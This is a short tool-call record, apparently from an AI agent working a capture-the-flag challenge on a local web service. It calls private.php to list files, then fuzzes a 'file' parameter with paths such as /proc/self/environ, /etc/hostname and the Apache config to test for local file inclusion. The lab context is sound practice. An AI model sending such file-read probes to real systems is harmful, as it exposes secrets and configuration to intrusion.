# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"private_action_ls","params":{"max-body-size":4096,"timeout":10,"url":"http://127.0.0.1:33003/private.php?action=1"},"reason":"利用 action 参数列出脚本当前目录文件","tool_name":"do_http_request"},{"identifier":"flag_path_candidates","params":{"concurrent":5,"fuzztag":true,"max-body-size":1200,"max-requests":20,"timeout":8,"url":"http://127.0.0.1:33003/private.php?file={{params(f)}}","variables":{"f":["/flag","/var/flag","/var/flag.txt","/var/www/flag","/var/www/flag.txt","/var/www/html/flag.txt","/tmp/flag","/tmp/flag.txt","/root/flag.txt","/opt/flag.txt","/app/flag.txt","/flag.php","/proc/self/environ","/etc/hostname","/proc/1/cmdline","/var/www/html/index.php","/Dockerfile","/etc/apache2/apache2.conf","/var/www/html/style.css","flag.txt"]}},"reason":"批量探测 flag 文件与容器信息路径","tool_name":"do_http_request"}],"identifier":"lfi_list_and_flag_paths"}
```

